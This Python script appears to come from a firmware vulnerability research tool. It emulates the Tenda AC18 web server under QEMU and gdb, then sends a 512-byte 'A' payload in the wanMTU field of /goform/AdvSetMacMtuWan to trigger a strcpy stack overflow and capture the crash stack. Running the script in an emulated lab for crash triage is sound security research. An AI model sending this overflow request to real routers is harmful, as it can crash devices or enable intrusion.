import json
import os
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path

sys.path.insert(0, '/home/vboxuser/truth35-dynamic-20261219')
from mango.dynamic import dynamic_runner
from mango.dynamic import dynamic_bof_offset as offset_probe
from mango.dynamic import poc_build

ROOTFS = '/home/vboxuser/ac15-rootfs'
BINARY = '/home/vboxuser/ac15-rootfs/bin/httpd-ac18'
OUT = Path('/home/vboxuser/cross-fw/tenda-ac18/dyn-rulefix/sub7343C_crash_stack.json')
HOST = '192.168.0.1'


def killp(proc):
    try:
        if proc is not None and proc.poll() is None:
            if hasattr(os, 'killpg'):
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            else:
                proc.kill()
        if proc is not None:
            proc.wait(timeout=3)
    except Exception:
        pass


# First set wans.flag=2 without the target request using the normal runner.
session_runtime = dynamic_runner.find_runtime('arm', ROOTFS, BINARY)
s = dynamic_runner.ServiceSession(session_runtime, port=80, host=HOST, bootstrap_path='/main.html', ready_timeout=10)
print('setter session start', s.start(), s.error, flush=True)
if s.ok:
    body = 'save=1&name0=wans.flag&value0=2'
    r = s.request({'function': 'sub_7343C', 'sink': 'strcpy', 'sink_category': 'bof',
                   'param': 'wans.flag', 'value': '2', 'path': '/goform/setcfm', 'method': 'POST',
                   'host': HOST, 'port': 80,
                   'headers': {'Host': '192.168.0.1:80', 'Content-Type': 'application/x-www-form-urlencoded',
                               'Content-Length': str(len(body.encode())), 'Connection': 'close'},
                   'body': body, 'channel': 'form', 'desc': 'set wans.flag=2'}, timeout=4.0)
    print('setter request', r.get('status'), r.get('signal'), flush=True)
s.stop()

runtime, reason = offset_probe.prepare_runtime('arm', ROOTFS, BINARY)
if not runtime:
    raise SystemExit(reason or 'cannot prepare gdb runtime')

work = Path(tempfile.mkdtemp(prefix='mango-crashstack-'))
gdb_path = work / 'crash.gdb'
gdb_out_path = work / 'gdb.txt'
qemu_out_path = work / 'qemu.txt'

gdb_arch, endian = offset_probe.gdb_settings('arm')
gport = offset_probe._free_port()
gdb_lines = [
    'set pagination off', 'set confirm off', 'set breakpoint pending on',
    'set architecture ' + gdb_arch, 'set endian ' + endian,
    'target remote :%d' % gport,
    'continue',
    'echo \\n===MANGO_CRASH_STACK===\\n',
    'bt',
    'echo \\n===MANGO_CRASH_REGS===\\n',
    'info registers',
    'echo \\n===MANGO_CRASH_DONE===\\n',
    'quit',
]
gdb_path.write_text('\n'.join(gdb_lines) + '\n', encoding='utf-8')
qemu_cmd = ['chroot', runtime['root'], runtime['guest_qemu'], '-g', str(gport),
            runtime['guest_bin']] + list(runtime.get('args') or [])
print('qemu starting', len(qemu_cmd), flush=True)
qemu = gdbp = None
out = {'setter': {'status': r.get('status') if 'r' in globals() else None},
       'runtime': runtime.get('label'), 'qemu_cmd': qemu_cmd, 'gdb_script': str(gdb_path)}
try:
    with qemu_out_path.open('wb') as qf:
        qemu = subprocess.Popen(qemu_cmd, stdin=subprocess.DEVNULL, stdout=qf,
                                stderr=subprocess.STDOUT, cwd=runtime['root'], start_new_session=True)
    time.sleep(0.8)
    if qemu.poll() is not None:
        raise RuntimeError('qemu exited before gdb: ' + qemu_out_path.read_text(errors='replace')[-1000:])
    with gdb_out_path.open('wb') as gf:
        gargs = [offset_probe.find_gdb(), '-batch', '-nx', '-x', str(gdb_path)]
        if shutil.which('script'):
            shell_cmd = ' '.join(offset_probe._q(x) for x in gargs)
            gdbp = subprocess.Popen(['script', '-qec', shell_cmd, '/dev/null'], stdin=subprocess.DEVNULL,
                                    stdout=gf, stderr=subprocess.STDOUT, start_new_session=True)
        else:
            gdbp = subprocess.Popen(gargs, stdin=subprocess.DEVNULL, stdout=gf,
                                    stderr=subprocess.STDOUT, start_new_session=True)
    ready, cookie, err = offset_probe._wait_service(HOST, 80, '/main.html', 15.0, gdbp)
    print('service ready', ready, 'cookie', bool(cookie), err, flush=True)
    out['ready'] = ready
    out['cookie'] = bool(cookie)
    if ready:
        body = 'wanMTU=' + 'A' * 512
        request = {'function': 'sub_7343C', 'sink': 'strcpy', 'sink_category': 'bof',
                   'param': 'wanMTU', 'value': 'A' * 512, 'path': '/goform/AdvSetMacMtuWan',
                   'method': 'POST', 'host': HOST, 'port': 80,
                   'headers': {'Host': '192.168.0.1:80', 'Content-Type': 'application/x-www-form-urlencoded',
                               'Content-Length': str(len(body.encode())), 'Connection': 'close'},
                   'body': body, 'channel': 'form', 'desc': 'sub_7343C trigger under gdb'}
        sent, serr = offset_probe._send_payload(request, HOST, 80, cookie, 4.0)
        print('sent', sent, serr, flush=True)
        out['sent'] = bool(sent)
        out['send_error'] = serr
        time.sleep(1.5)
    out['gdb_text'] = gdb_out_path.read_text(encoding='utf-8', errors='replace')
    out['qemu_tail'] = qemu_out_path.read_text(encoding='utf-8', errors='replace')[-5000:]
finally:
    killp(gdbp); killp(qemu)
    OUT.write_text(json.dumps(out, ensure_ascii=False, indent=2), encoding='utf-8')
    print('wrote', OUT, flush=True)
    shutil.rmtree(work, ignore_errors=True)
